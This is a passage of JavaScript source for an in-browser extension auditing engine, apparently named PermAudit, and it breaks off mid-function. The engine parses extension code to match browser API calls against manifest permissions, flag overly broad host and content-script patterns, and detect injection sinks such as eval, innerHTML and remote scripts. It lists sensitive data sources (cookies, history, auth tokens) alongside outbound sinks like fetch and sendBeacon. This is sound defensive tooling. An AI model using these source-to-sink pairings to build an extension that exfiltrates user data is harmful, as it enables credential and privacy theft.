/**
 * extension/engine.js
 * In-browser PermAudit AST analysis engine.
 * Runs directly in the browser extension using window.acorn and window.acorn.walk.
 */

(function (root) {
  const BROWSER_ROOTS = new Set(['browser', 'chrome']);

  function getWalk() {
    return (root.acorn && root.acorn.walk) || root.acornWalk || root.walk;
  }

  const API_PERMISSION_MAP = {
    alarms: 'alarms',
    bookmarks: 'bookmarks',
    browsingData: 'browsingData',
    cookies: 'cookies',
    declarativeNetRequest: 'declarativeNetRequest',
    downloads: 'downloads',
    history: 'history',
    identity: 'identity',
    idle: 'idle',
    management: 'management',
    menus: 'menus',
    contextMenus: 'contextMenus',
    notifications: 'notifications',
    privacy: 'privacy',
    proxy: 'proxy',
    scripting: 'scripting',
    search: 'search',
    sessions: 'sessions',
    storage: 'storage',
    topSites: 'topSites',
    webNavigation: 'webNavigation',
    webRequest: 'webRequest',
    offscreen: 'offscreen',
    sidePanel: 'sidePanel',
    tabGroups: 'tabGroups',
    userScripts: 'userScripts',
    debugger: 'debugger',
    pageCapture: 'pageCapture',
    tabCapture: 'tabCapture',
    desktopCapture: 'desktopCapture',
    power: 'power',
    tts: 'tts',
    fontSettings: 'fontSettings',
    gcm: 'gcm',
    // Built-in / no-permission or contextual APIs
    tabs: null,
    runtime: null,
    i18n: null,
    action: null,
    browserAction: null,
    pageAction: null,
    commands: null,
    extension: null,
    permissions: null,
    windows: null,
  };

  const PERMISSION_RULES = Object.entries(API_PERMISSION_MAP).flatMap(([ns, perm]) => [
    { pattern: `browser.${ns}`, requiredPermission: perm },
    { pattern: `chrome.${ns}`, requiredPermission: perm },
  ]);

  const HIGH_SENSITIVITY_PREFIXES = [
    'browser.cookies',
    'chrome.cookies',
    'browser.history',
    'chrome.history',
    'browser.bookmarks',
    'chrome.bookmarks',
    'browser.topSites',
    'chrome.topSites',
    'browser.identity.getAuthToken',
    'chrome.identity.getAuthToken',
    'browser.identity.getProfileUserInfo',
    'chrome.identity.getProfileUserInfo',
  ];

  const SENSITIVE_PREFIXES = [
    ...HIGH_SENSITIVITY_PREFIXES,
    'browser.storage',
    'chrome.storage',
  ];

  function lookupPermission(apiPath) {
    for (const entry of PERMISSION_RULES) {
      if (apiPath === entry.pattern || apiPath.startsWith(entry.pattern + '.')) {
        return {
          requiredPermission: entry.requiredPermission,
          mapped: true,
        };
      }
    }
    return { requiredPermission: null, mapped: false };
  }

  function isHighSensitivitySource(apiPath) {
    if (!apiPath) return false;
    return HIGH_SENSITIVITY_PREFIXES.some(prefix => apiPath === prefix || apiPath.startsWith(prefix + '.'));
  }

  function isSensitiveSource(apiPath) {
    if (!apiPath) return false;
    return SENSITIVE_PREFIXES.some(prefix => apiPath === prefix || apiPath.startsWith(prefix + '.'));
  }

  const GLOBAL_WRAPPERS = new Set(['window', 'self', 'globalThis']);
  const SENSITIVE_TAB_PROPS = new Set(['url', 'title', 'favIconUrl']);
  const INDETERMINATE_STATIC_PERMISSIONS = new Set(['unlimitedStorage', 'background']);
  const BROAD_HOST_PATTERNS = new Set(['<all_urls>', '*://*/*', 'http://*/*', 'https://*/*', '*://*:*/*']);

  function resolveStaticString(node, constStringMap) {
    if (!node) return null;
    if (node.type === 'Literal' && typeof node.value === 'string') return node.value;
    if (node.type === 'TemplateLiteral' && node.expressions.length === 0 && node.quasis.length === 1) {
      return node.quasis[0].value.cooked;
    }
    if (node.type === 'Identifier' && constStringMap && constStringMap.has(node.name)) {
      return constStringMap.get(node.name);
    }
    if (node.type === 'BinaryExpression' && node.operator === '+') {
      const left = resolveStaticString(node.left, constStringMap);
      const right = resolveStaticString(node.right, constStringMap);
      if (left !== null && right !== null) return left + right;
    }
    return null;
  }

  function parseSource(source, filename) {
    const baseOpts = { ecmaVersion: 'latest', locations: true, allowHashBang: true };
    try {
      const ast = root.acorn.parse(source, { ...baseOpts, sourceType: 'module' });
      return { ast, error: null };
    } catch {
      try {
        const ast = root.acorn.parse(source, { ...baseOpts, sourceType: 'script' });
        return { ast, error: null };
      } catch (err) {
        return {
          ast: null,
          error: {
            file: filename,
            message: err.message,
            line: err.loc ? err.loc.line : null,
            column: err.loc ? err.loc.column : null,
          },
        };
      }
    }
  }

  function resolveApiInit(node, aliasMap, getterMap = null) {
    if (!node) return null;
    if (node.type === 'Identifier') {
      if (BROWSER_ROOTS.has(node.name)) return node.name;
      if (aliasMap.has(node.name)) return aliasMap.get(node.name);
      return null;
    }
    if (node.type === 'MemberExpression' && !node.computed && node.property.type === 'Identifier') {
      if (node.object.type === 'Identifier' && GLOBAL_WRAPPERS.has(node.object.name) && BROWSER_ROOTS.has(node.property.name)) {
        return node.property.name;
      }
      const objRoot = resolveApiInit(node.object, aliasMap, getterMap);
      if (objRoot) return `${objRoot}.${node.property.name}`;
    }
    if (node.type === 'LogicalExpression' && (node.operator === '||' || node.operator === '??')) {
      return resolveApiInit(node.left, aliasMap, getterMap) || resolveApiInit(node.right, aliasMap, getterMap);
    }
    if (node.type === 'ConditionalExpression') {
      return resolveApiInit(node.consequent, aliasMap, getterMap) || resolveApiInit(node.alternate, aliasMap, getterMap);
    }
    if (node.type === 'CallExpression' && (node.callee.type === 'FunctionExpression' || node.callee.type === 'ArrowFunctionExpression')) {
      if (node.callee.expression && node.callee.body) {
        return resolveApiInit(node.callee.body, aliasMap, getterMap);
      }
      if (node.callee.body && node.callee.body.type === 'BlockStatement') {
        for (const stmt of node.callee.body.body) {
          if (stmt.type === 'ReturnStatement' && stmt.argument) {
            const ret = resolveApiInit(stmt.argument, aliasMap, getterMap);
            if (ret) return ret;
          }
        }
      }
    }
    if (node.type === 'CallExpression' && node.callee.type === 'Identifier' && getterMap && getterMap.has(node.callee.name)) {
      return getterMap.get(node.callee.name);
    }
    return null;
  }

  function resolveAliases(ast) {
    const aliasMap = new Map();
    const destructuredMap = new Map();
    const constStringMap = new Map();
    const getterMap = new Map();

    function bindResolved(name, resolvedRoot) {
      if (!name || !resolvedRoot) return;
      if (BROWSER_ROOTS.has(resolvedRoot)) aliasMap.set(name, resolvedRoot);
      else destructuredMap.set(name, resolvedRoot);
    }

    getWalk().simple(ast, {
      FunctionDeclaration(node) {
        if (!node.id || !node.body || !node.body.body) return;
        for (const stmt of node.body.body) {
          if (stmt.type === 'ReturnStatement' && stmt.argument) {
            const res = resolveApiInit(stmt.argument, aliasMap, getterMap);
            if (res) {
              getterMap.set(node.id.name, res);
              break;
            }
          }
        }
      },
      VariableDeclaration(node) {
        for (const declarator of node.declarations) {
          if (!declarator.init) continue;
          const init = declarator.init;
          const id = declarator.id;

          if (id.type === 'Identifier') {
            if (init.type === 'ArrowFunctionExpression' || init.type === 'FunctionExpression') {
              if (init.expression && init.body) {
                const res = resolveApiInit(init.body, aliasMap, getterMap);
                if (res) getterMap.set(id.name, res);
              } else if (init.body && init.body.type === 'BlockStatement') {
                for (const stmt of init.body.body) {
                  if (stmt.type === 'ReturnStatement' && stmt.argument) {
                    const res = resolveApiInit(stmt.argument, aliasMap, getterMap);
                    if (res) {
                      getterMap.set(id.name, res);
                      break;
                    }
                  }
                }
              }
            }
            const resolvedRoot = resolveApiInit(init, aliasMap, getterMap);
            if (resolvedRoot) {
              bindResolved(id.name, resolvedRoot);
              continue;
            }
            if (node.kind === 'const') {
              const strVal = resolveStaticString(init, constStringMap);
              if (strVal !== null) constStringMap.set(id.name, strVal);
            }
            continue;
          }

          if (id.type === 'ObjectPattern') {
            const resolvedBase = resolveApiInit(init, aliasMap, getterMap);
            if (!resolvedBase) continue;
            for (const prop of id.properties) {
              if (prop.type !== 'Property' || prop.key.type !== 'Identifier') continue;
              const memberName = prop.key.name;
              const localName = prop.value.type === 'Identifier' ? prop.value.name : prop.key.name;
              destructuredMap.set(localName, `${resolvedBase}.${memberName}`);
            }
          }
        }
      },
      AssignmentExpression(node) {
        if (node.left.type !== 'Identifier') return;
        const resolvedRoot = resolveApiInit(node.right, aliasMap, getterMap);
        if (resolvedRoot) bindResolved(node.left.name, resolvedRoot);
      },
    });

    return { aliasMap, destructuredMap, constStringMap };
  }

  function extractApiUsage(ast, filename, aliasMap, destructuredMap, constStringMap = new Map()) {
    const detectedApis = [];
    const unresolvedAccesses = [];
    const contextHints = {
      tabsSensitiveRead: false,
      webRequestBlocking: false,
      clipboardRead: false,
      clipboardWrite: false,
      geolocation: false,
      storageUsed: false,
      activeTabUsed: false,
    };

    function resolveChain(node) {
      const parts = [];
      let current = node;
      if (current.type === 'ChainExpression') current = current.expression;

      while (current && current.type === 'MemberExpression') {
        if (current.computed) {
          const staticKey = resolveStaticString(current.property, constStringMap);
          if (staticKey !== null) {
            parts.unshift({ name: staticKey, computed: true });
          } else {
            return { unresolved: true, node: current };
          }
        } else {
          if (current.property.type !== 'Identifier') return null;
          parts.unshift({ name: current.property.name, computed: false });
        }
        current = current.object;
        if (current && current.type === 'ChainExpression') current = current.expression;
      }

      if (!current || current.type !== 'Identifier') return null;
      let rootName = current.name;

      if (GLOBAL_WRAPPERS.has(rootName) && parts.length >= 1 && BROWSER_ROOTS.has(parts[0].name)) {
        rootName = parts.shift().name;
      }

      if (BROWSER_ROOTS.has(rootName)) {
        if (parts.length < 1) return null;
        const namespace = parts[0].name;
        const method = parts.length >= 2 ? parts[1].name : null;
        const hasComputed = parts.some(p => p.computed);
        return {
          apiPath: method ? `${rootName}.${namespace}.${method}` : `${rootName}.${namespace}`,
          namespacePath: `${rootName}.${namespace}`,
          detectionMethod: hasComputed ? 'constant-property' : 'direct',
          confidence: 'high',
          unresolved: false,
        };
      }

      if (aliasMap.has(rootName)) {
        const actualRoot = aliasMap.get(rootName);
        if (parts.length < 1) return null;
        const namespace = parts[0].name;
        const method = parts.length >= 2 ? parts[1].name : null;
        return {
          apiPath: method ? `${actualRoot}.${namespace}.${method}` : `${actualRoot}.${namespace}`,
          namespacePath: `${actualRoot}.${namespace}`,
          detectionMethod: 'alias',
          confidence: 'high',
          unresolved: false,
        };
      }

      if (destructuredMap.has(rootName)) {
        const prefix = destructuredMap.get(rootName);
        const prefixDots = (prefix.match(/\./g) || []).length;
        const method = prefixDots === 1 && parts.length >= 1 ? parts[0].name : null;
        const namespacePath = prefixDots >= 2 ? prefix.split('.').slice(0, 2).join('.') : prefix;
        return {
          apiPath: method ? `${prefix}.${method}` : prefix,
          namespacePath,
          detectionMethod: 'destructuring',
          confidence: 'medium',
          unresolved: false,
        };
      }

      return null;
    }

    getWalk().simple(ast, {
      MemberExpression(node) {
        if (!node.computed && node.property.type === 'Identifier' && SENSITIVE_TAB_PROPS.has(node.property.name)) {
          if (node.object.type === 'Identifier' && /tab/i.test(node.object.name)) {
            contextHints.tabsSensitiveRead = true;
          }
        }

        if (
          !node.computed &&
          node.object.type === 'MemberExpression' &&
          node.object.object.type === 'Identifier' &&
          node.object.object.name === 'navigator' &&
          node.object.property.type === 'Identifier'
        ) {
          if (node.object.property.name === 'clipboard' && node.property.type === 'Identifier') {
            if (node.property.name.startsWith('read')) contextHints.clipboardRead = true;
            if (node.property.name.startsWith('write')) contextHints.clipboardWrite = true;
          }
          if (node.object.property.name === 'geolocation') contextHints.geolocation = true;
        }

        const result = resolveChain(node);
        if (!result) return;

        if (result.unresolved) {
          const objResult = resolveChain(node.object);
          const isBrowserRooted =
            (node.object.type === 'Identifier' && (BROWSER_ROOTS.has(node.object.name) || aliasMap.has(node.object.name))) ||
            (objResult && !objResult.unresolved);

          if (isBrowserRooted) {
            unresolvedAccesses.push({
              file: filename,
              line: node.loc.start.line,
              column: node.loc.start.column,
              description: 'Dynamic property access on browser-rooted object; cannot resolve statically.',
              pattern: 'browser[expr]',
            });
          }
          return;
        }

        const dotCount = (result.apiPath.match(/\./g) || []).length;
        if (dotCount < 1) return;

        if (result.namespacePath && result.namespacePath.endsWith('.storage')) {
          contextHints.storageUsed = true;
        } else if (result.namespacePath && result.namespacePath.endsWith('.scripting')) {
          contextHints.activeTabUsed = true;
        }

        detectedApis.push({
          file: filename,
          line: node.loc.start.line,
          column: node.loc.start.column,
          apiPath: result.apiPath,
          namespacePath: result.namespacePath,
          detectionMethod: result.detectionMethod,
          confidence: result.confidence,
        });
      },

      CallExpression(node) {
        let callee = node.callee;
        if (callee.type === 'ChainExpression') callee = callee.expression;

        if (callee.type === 'Identifier' && destructuredMap.has(callee.name)) {
          const fullPath = destructuredMap.get(callee.name);
          if ((fullPath.match(/\./g) || []).length >= 2) {
            detectedApis.push({
              file: filename,
              line: node.loc.start.line,
              column: node.loc.start.column,
              apiPath: fullPath,
              namespacePath: fullPath.split('.').slice(0, 2).join('.'),
              detectionMethod: 'destructuring',
              confidence: 'medium',
            });
          }
        }

        const chain = callee.type === 'MemberExpression' ? resolveChain(callee) : null;
        if (chain && !chain.unresolved) {
          if (chain.namespacePath && chain.namespacePath.endsWith('.scripting')) contextHints.activeTabUsed = true;
          if (chain.apiPath.endsWith('.tabs.captureVisibleTab')) {
            contextHints.tabsSensitiveRead = true;
            contextHints.activeTabUsed = true;
          }
          if (chain.apiPath.endsWith('.tabs.executeScript') || chain.apiPath.endsWith('.tabs.insertCSS') || chain.apiPath.endsWith('.tabs.removeCSS')) {
            contextHints.activeTabUsed = true;
          }
          if (chain.apiPath.endsWith('.tabs.query')) {
            contextHints.activeTabUsed = true;
            if (node.arguments[0] && node.arguments[0].type === 'ObjectExpression') {
              for (const prop of node.arguments[0].properties) {
                if (prop.type === 'Property' && prop.key.type === 'Identifier' && SENSITIVE_TAB_PROPS.has(prop.key.name)) {
                  contextHints.tabsSensitiveRead = true;
                }
              }
            }
          }
          if (
            chain.namespacePath &&
            chain.namespacePath.endsWith('.webRequest') &&
            callee.property &&
            callee.property.type === 'Identifier' &&
            callee.property.name === 'addListener'
          ) {
            const extraInfo = node.arguments[2];
            if (extraInfo && extraInfo.type === 'ArrayExpression') {
              for (const el of extraInfo.elements) {
                if (resolveStaticString(el, constStringMap) === 'blocking') contextHints.webRequestBlocking = true;
              }
            }
          }
        }

        if (
          callee.type === 'MemberExpression' &&
          callee.object.type === 'Identifier' &&
          callee.object.name === 'document' &&
          callee.property.type === 'Identifier' &&
          callee.property.name === 'execCommand'
        ) {
          const cmd = resolveStaticString(node.arguments[0], constStringMap);
          if (cmd === 'paste') contextHints.clipboardRead = true;
          if (cmd === 'copy' || cmd === 'cut') contextHints.clipboardWrite = true;
        }
      },
    });

    const byLocation = new Map();
    for (const api of detectedApis) {
      const key = `${api.file}:${api.line}:${api.column}`;
      const existing = byLocation.get(key);
      if (!existing || api.apiPath.length > existing.apiPath.length) {
        byLocation.set(key, api);
      }
    }

    return {
      detectedApis: Array.from(byLocation.values()),
      unresolvedAccesses,
      contextHints,
    };
  }

  function isHostPattern(token) {
    return typeof token === 'string' && (token === '<all_urls>' || token.includes('://') || token.startsWith('*://'));
  }

  function splitManifestPermissions(manifest) {
    const apiPermissions = [];
    const hostPermissions = [];
    const optionalPermissions = [];
    for (const item of manifest.permissions || []) {
      if (isHostPattern(item)) hostPermissions.push(item);
      else apiPermissions.push(item);
    }
    for (const host of manifest.host_permissions || []) {
      if (!hostPermissions.includes(host)) hostPermissions.push(host);
    }
    for (const opt of manifest.optional_permissions || []) {
      if (isHostPattern(opt)) {
        if (!hostPermissions.includes(opt)) hostPermissions.push(opt);
      } else {
        optionalPermissions.push(opt);
      }
    }
    return { apiPermissions, optionalPermissions, hostPermissions };
  }

  function extractUrlFromNode(node, constStringMap) {
    const exact = resolveStaticString(node, constStringMap);
    if (exact !== null) return { url: exact, isPartial: false };
    if (node && node.type === 'TemplateLiteral' && node.quasis.length > 0) {
      const prefix = node.quasis[0].value.cooked || '';
      if (/^(https?|wss?):\/\/[^/]+/i.test(prefix)) return { url: prefix, isPartial: true };
    }
    if (node && node.type === 'BinaryExpression' && node.operator === '+') {
      const leftPrefix = extractUrlFromNode(node.left, constStringMap);
      if (leftPrefix && /^(https?|wss?):\/\/[^/]+/i.test(leftPrefix.url)) return { url: leftPrefix.url, isPartial: true };
    }
    return null;
  }

  function extractHostEvidence(ast, filename, constStringMap) {
    const urls = [];
    let hasDynamicUrls = false;
    const fetchAliases = new Set(['fetch']);

    function recordUrlArg(argNode, apiName, line, column) {
      if (!argNode) return;
      const extracted = extractUrlFromNode(argNode, constStringMap);
      if (extracted) {
        try {
          const parsed = new URL(extracted.url);
          if (['http:', 'https:', 'ws:', 'wss:'].includes(parsed.protocol)) {
            const scheme = parsed.protocol.startsWith('ws') ? parsed.protocol.replace('ws', 'http') : parsed.protocol;
            urls.push({ file: filename, line, column, api: apiName, rawUrl: extracted.url, originPattern: `${scheme}//${parsed.host}/*`, host: parsed.host });
            return;
          }
        } catch {
          if (!extracted.url.startsWith('http') && !extracted.url.startsWith('ws')) return;
        }
      }
      hasDynamicUrls = true;
    }

    getWalk().simple(ast, {
      VariableDeclarator(node) {
        if (node.id.type !== 'Identifier' || !node.init) return;
        const init = node.init;
        if (init.type === 'Identifier' && fetchAliases.has(init.name)) {
          fetchAliases.add(node.id.name);
        } else if (init.type === 'MemberExpression' && !init.computed && init.object.type === 'Identifier' &&
            GLOBAL_WRAPPERS.has(init.object.name) && init.property.type === 'Identifier' && init.property.name === 'fetch') {
          fetchAliases.add(node.id.name);
        }
      },
      CallExpression(node) {
        const callee = node.callee;
        if (callee.type === 'Identifier' && fetchAliases.has(callee.name)) {
          recordUrlArg(node.arguments[0], 'fetch', node.loc.start.line, node.loc.start.column);
        } else if (callee.type === 'MemberExpression' && !callee.computed && callee.property.type === 'Identifier') {
          if (callee.object.type === 'Identifier' && GLOBAL_WRAPPERS.has(callee.object.name) && callee.property.name === 'fetch') {
            recordUrlArg(node.arguments[0], 'fetch', node.loc.start.line, node.loc.start.column);
          } else if (callee.property.name === 'open' && node.arguments.length >= 2) {
            recordUrlArg(node.arguments[1], 'XMLHttpRequest.open', node.loc.start.line, node.loc.start.column);
          } else if (callee.object.type === 'Identifier' && callee.object.name === 'navigator' && callee.property.name === 'sendBeacon') {
            recordUrlArg(node.arguments[0], 'navigator.sendBeacon', node.loc.start.line, node.loc.start.column);
          }
        }
      },
      NewExpression(node) {
        if (node.callee.type === 'Identifier' && ['WebSocket', 'EventSource', 'URL'].includes(node.callee.name)) {
          recordUrlArg(node.arguments[0], `new ${node.callee.name}`, node.loc.start.line, node.loc.start.column);
        } else if (node.callee.type === 'MemberExpression' && !node.callee.computed && node.callee.object.type === 'Identifier' &&
            GLOBAL_WRAPPERS.has(node.callee.object.name) && node.callee.property.type === 'Identifier' &&
            (node.callee.property.name === 'WebSocket' || node.callee.property.name === 'EventSource')) {
          recordUrlArg(node.arguments[0], `new ${node.callee.property.name}`, node.loc.start.line, node.loc.start.column);
        }
      },
    });
    return { urls, hasDynamicUrls };
  }

  function analyzeHostPermissions(hostPermissions, hostEvidence) {
    const findings = [];
    const urls = hostEvidence.urls || [];
    const hasDynamicUrls = Boolean(hostEvidence.hasDynamicUrls);
    const uniqueOrigins = [...new Set(urls.map(u => u.originPattern))].sort();

    for (const declared of hostPermissions) {
      if (!BROAD_HOST_PATTERNS.has(declared)) continue;
      if (hasDynamicUrls) {
        findings.push({
          type: 'broad-host', declared, suggested: [], canNarrow: false, confidence: 'low',
          description: `Broad host permission '${declared}' declared, but dynamic URL calls prevent safely narrowing.`,
          evidence: urls,
        });
      } else if (uniqueOrigins.length > 0) {
        findings.push({
          type: 'broad-host', declared, suggested: uniqueOrigins, canNarrow: true, confidence: 'medium',
          description: `Broad host permission '${declared}' can potentially be narrowed to: ${uniqueOrigins.join(', ')}.`,
          evidence: urls,
        });
      } else {
        findings.push({
          type: 'broad-host', declared, suggested: [], canNarrow: false, confidence: 'low',
          description: `Broad host permission '${declared}' declared with no static outbound URLs observed.`,
          evidence: [],
        });
      }
    }
    return { findings, observedOrigins: uniqueOrigins };
  }

  function isWildcardTldOrBroad(pattern) {
    if (typeof pattern !== 'string') return false;
    if (BROAD_HOST_PATTERNS.has(pattern)) return true;
    return /^(\*|https?):\/\/\*\.[^./]+\/\*?$/i.test(pattern.trim());
  }

  function analyzeManifestAttackSurface(manifest = {}, hostPermissions = []) {
    const surfaceFindings = [];
    const seen = new Set();
    const addSurface = (entry) => {
      const key = `${entry.type}:${entry.declared}`;
      if (seen.has(key)) return;
      seen.add(key);
      surfaceFindings.push(entry);
    };

    for (const host of hostPermissions) {
      if (!BROAD_HOST_PATTERNS.has(host) && isWildcardTldOrBroad(host)) {
        addSurface({
          type: 'wildcard-domain',
          declared: host,
          suggested: [],
          canNarrow: false,
          confidence: 'medium',
          description: `Wildcard top-level host pattern '${host}' grants access across many unrelated domains.`,
          evidence: [],
        });
      }
    }
    for (const cs of manifest.content_scripts || []) {
      for (const pattern of cs.matches || []) {
        if (isWildcardTldOrBroad(pattern)) {
          addSurface({
            type: 'broad-content-script',
            declared: pattern,
            suggested: [],
            canNarrow: false,
            confidence: 'high',
            description: `Content script injects extension code into broad pattern '${pattern}'.`,
            evidence: [],
          });
        }
      }
    }
    for (const extMatch of manifest.externally_connectable?.matches || []) {
      if (isWildcardTldOrBroad(extMatch)) {
        addSurface({
          type: 'broad-externally-connectable',
          declared: extMatch,
          suggested: [],
          canNarrow: false,
          confidence: 'high',
          description: `externally_connectable allows '${extMatch}' websites to message this extension directly.`,
          evidence: [],
        });
      }
    }
    for (const war of manifest.web_accessible_resources || []) {
      if (war && typeof war === 'object' && Array.isArray(war.matches)) {
        for (const m of war.matches) {
          if (isWildcardTldOrBroad(m)) {
            addSurface({
              type: 'broad-web-accessible',
              declared: m,
              suggested: [],
              canNarrow: false,
              confidence: 'medium',
              description: `web_accessible_resources exposes extension assets to '${m}'.`,
              evidence: [],
            });
          }
        }
      }
    }
    return surfaceFindings;
  }

  const DOM_HTML_PROP_SINKS = new Set(['innerHTML', 'outerHTML']);
  const DOM_HTML_METHOD_SINKS = new Set(['insertAdjacentHTML', 'createContextualFragment']);
  const DOC_WRITE_METHODS = new Set(['write', 'writeln']);
  const TIMER_FUNCS = new Set(['setTimeout', 'setInterval']);
  const VENDOR_FILENAME_RE = /(?:^|\/)(?:jquery|react|react-dom|lodash|underscore|moment|dayjs|chart|d3|three|bootstrap|tailwind|jszip|acorn|pdf(?:\.worker)?|codemirror|pako|marked|prism(?:js)?|highlight(?:\.pack)?|dexie|dompurify|vue|lucide|lz-string)(?:[-.@\d]*)(?:\.min)?\.m?js$/i;
  const VENDOR_BANNER_RE = /(?:jQuery v\d|@license React|Lodash <https:\/\/lodash\.com|JSZip v\d|Acorn\b|Bootstrap v\d|CodeMirror|pako\b|Marked\b|PrismJS|Dexie\.js|DOMPurify|Vue\.js)/i;
  const BROWSER_API_TOKEN_RE = /\b(?:browser|chrome)\s*(?:\.|\[)/;
  const API_OR_CONTEXT_HINT_RE = /\b(?:browser|chrome|clipboard|geolocation|execCommand)\b|tab/i;
  const SINK_HINT_RE = /\b(?:fetch|XMLHttpRequest|WebSocket|sendBeacon)\b/;
  const HOST_HINT_RE = /\b(?:fetch|open|sendBeacon|WebSocket|EventSource|URL)\b/;
  const INJECTION_HINT_RE = /\b(?:eval|Function|setTimeout|setInterval|innerHTML|outerHTML|insertAdjacentHTML|createContextualFragment|write|writeln|postMessage|executeScript)\b/;

  function isEmptyStringLiteral(node) {
    if (!node) return false;
    if (node.type === 'Literal' && node.value === '') return true;
    return node.type === 'TemplateLiteral' && node.expressions.length === 0 && node.quasis.every(q => q.value.cooked === '');
  }

  function isStaticOnlyExpression(node) {
    if (!node) return false;
    if (node.type === 'Literal') return true;
    if (node.type === 'TemplateLiteral' && node.expressions.length === 0) return true;
    if (node.type === 'BinaryExpression' && node.operator === '+') {
      return isStaticOnlyExpression(node.left) && isStaticOnlyExpression(node.right);
    }
    return false;
  }

  function isStringLikeNode(node) {
    if (!node) return false;
    if (node.type === 'Literal' && typeof node.value === 'string') return true;
    if (node.type === 'TemplateLiteral') return true;
    if (node.type === 'BinaryExpression' && node.operator === '+') {
      return isStringLikeNode(node.left) || isStringLikeNode(node.right);
    }
    return false;
  }

  function extractInjectionRisks(ast, filename) {
    const risks = [];
    if (!ast) return risks;
    const pushRisk = (item) => risks.push({
      type: item.type,
      severity: item.severity,
      file: filename,
      line: item.line ?? 1,
      column: item.column ?? 0,
      sink: item.sink,
      description: item.description,
      remediation: item.remediation,
    });

    getWalk().simple(ast, {
      CallExpression(node) {
        const { callee } = node;
        const line = node.loc?.start.line ?? 1;
        const column = node.loc?.start.column ?? 0;

        if (callee.type === 'Identifier' && callee.name === 'eval') {
          pushRisk({ type: 'eval-call', severity: 'critical', line, column, sink: 'eval()', description: 'Direct eval() call executes strings as JavaScript and enables arbitrary code injection.', remediation: 'Replace eval() with JSON.parse() or explicit lookup tables.' });
          return;
        }
        if (callee.type === 'SequenceExpression' && callee.expressions.some(e => e.type === 'Identifier' && e.name === 'eval')) {
          pushRisk({ type: 'eval-call', severity: 'critical', line, column, sink: 'indirect eval()', description: 'Indirect eval() call executes strings in global scope and bypasses static checks.', remediation: 'Remove indirect eval() and use safe structured parsing.' });
          return;
        }
        if (callee.type === 'Identifier' && callee.name === 'Function') {
          pushRisk({ type: 'new-function', severity: 'critical', line, column, sink: 'Function()', description: 'Function() constructor compiles runtime strings into executable code.', remediation: 'Use static functions instead of runtime code compilation.' });
          return;
        }
        if (callee.type === 'Identifier' && TIMER_FUNCS.has(callee.name) && node.arguments.length >= 1) {
          const firstArg = node.arguments[0];
          if (isStringLikeNode(firstArg) && !isEmptyStringLiteral(firstArg)) {
            pushRisk({ type: 'dynamic-timer-string', severity: 'high', line, column, sink: `${callee.name}(string)`, description: `${callee.name}() receives a string argument, acting like eval().`, remediation: `Pass a function callback to ${callee.name}() instead of a code string.` });
          }
          return;
        }
        if (callee.type === 'MemberExpression' && !callee.computed && callee.property.type === 'Identifier') {
          const propName = callee.property.name;
          if (callee.object.type === 'Identifier' && GLOBAL_WRAPPERS.has(callee.object.name) && propName === 'eval') {
            pushRisk({ type: 'eval-call', severity: 'critical', line, column, sink: `${callee.object.name}.eval()`, description: `${callee.object.name}.eval() executes runtime strings as JavaScript.`, remediation: 'Replace eval() with structured JSON parsing or static handlers.' });
            return;
          }
          if (callee.object.type === 'Identifier' && callee.object.name === 'document' && DOC_WRITE_METHODS.has(propName)) {
            if (isStaticOnlyExpression(node.arguments[0])) return;
            pushRisk({ type: 'dom-xss-sink', severity: 'high', line, column, sink: `document.${propName}()`, description: `document.${propName}() writes dynamic HTML directly to the document, creating XSS injection risk.`, remediation: 'Use DOM element creation (createElement + textContent) instead.' });
            return;
          }
          if (DOM_HTML_METHOD_SINKS.has(propName)) {
            const htmlArg = propName === 'insertAdjacentHTML' ? node.arguments[1] : node.arguments[0];
            if (isStaticOnlyExpression(htmlArg)) return;
            pushRisk({ type: 'dom-xss-sink', severity: 'high', line, column, sink: `${propName}()`, description: `${propName}() parses dynamic HTML strings into the DOM and risks XSS if input is untrusted.`, remediation: 'Build nodes with document.createElement() and textContent.' });
            return;
          }
          if (propName === 'postMessage' && node.arguments.length >= 2 && node.arguments[1].type === 'Literal' && node.arguments[1].value === '*') {
            pushRisk({ type: 'unsafe-postmessage', severity: 'medium', line, column, sink: 'postMessage(*)', description: "postMessage() uses wildcard origin '*', exposing messages to any listening frame or page.", remediation: 'Specify the exact expected target origin instead of "*".' });
            return;
          }
          if (propName === 'executeScript') {
            const optionsArg = node.arguments.find(arg => arg && arg.type === 'ObjectExpression');
            if (optionsArg && optionsArg.properties.some(p => p.type === 'Property' && p.key.type === 'Identifier' && p.key.name === 'code')) {
              pushRisk({ type: 'dynamic-execute-script', severity: 'critical', line, column, sink: 'executeScript({ code })', description: 'executeScript({ code: ... }) injects raw code strings into web pages (unsafe and banned in MV3).', remediation: 'Use chrome.scripting.executeScript with a static file or function reference.' });
            }
          }
        }
      },
      NewExpression(node) {
        if (node.callee.type === 'Identifier' && node.callee.name === 'Function') {
          pushRisk({ type: 'new-function', severity: 'critical', line: node.loc?.start.line ?? 1, column: node.loc?.start.column ?? 0, sink: 'new Function()', description: 'new Function() compiles runtime strings into executable JavaScript.', remediation: 'Replace runtime code generation with static functions.' });
        }
      },
      AssignmentExpression(node) {
        if (node.left.type === 'MemberExpression' && !node.left.computed && node.left.property.type === 'Identifier' && DOM_HTML_PROP_SINKS.has(node.left.property.name)) {
          if (isEmptyStringLiteral(node.right) || isStaticOnlyExpression(node.right)) return;
          pushRisk({ type: 'dom-xss-sink', severity: 'high', line: node.loc?.start.line ?? 1, column: node.loc?.start.column ?? 0, sink: `.${node.left.property.name} =`, description: `Assigning dynamic HTML to .${node.left.property.name} can execute injected scripts if input is untrusted.`, remediation: 'Use .textContent or safe DOM node APIs instead of raw HTML assignment.' });
        }
      },
    });
    return risks;
  }

  function extractHtmlInjectionRisks(htmlSource, filename) {
    const risks = [];
    if (!htmlSource || typeof htmlSource !== 'string') return risks;
    const scriptRegex = /<script\b([^>]*)>([\s\S]*?)<\/script>/gi;
    const srcAttrRegex = /\bsrc\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i;
    let match;
    while ((match = scriptRegex.exec(htmlSource)) !== null) {
      const attrs = match[1] || '';
      const body = (match[2] || '').trim();
      const line = htmlSource.slice(0, match.index).split('\n').length;
      const srcMatch = srcAttrRegex.exec(attrs);
      if (srcMatch) {
        const rawSrc = (srcMatch[1] ?? srcMatch[2] ?? srcMatch[3] ?? '').trim();
        if (/^https?:\/\//i.test(rawSrc)) {
          risks.push({ type: 'remote-script-html', severity: 'critical', file: filename, line, column: 0, sink: `<script src="${rawSrc}">`, description: `HTML loads remote JavaScript from ${rawSrc}, allowing external code updates outside the extension package.`, remediation: 'Bundle vetted scripts locally inside the extension package.' });
        }
      } else if (body.length > 0) {
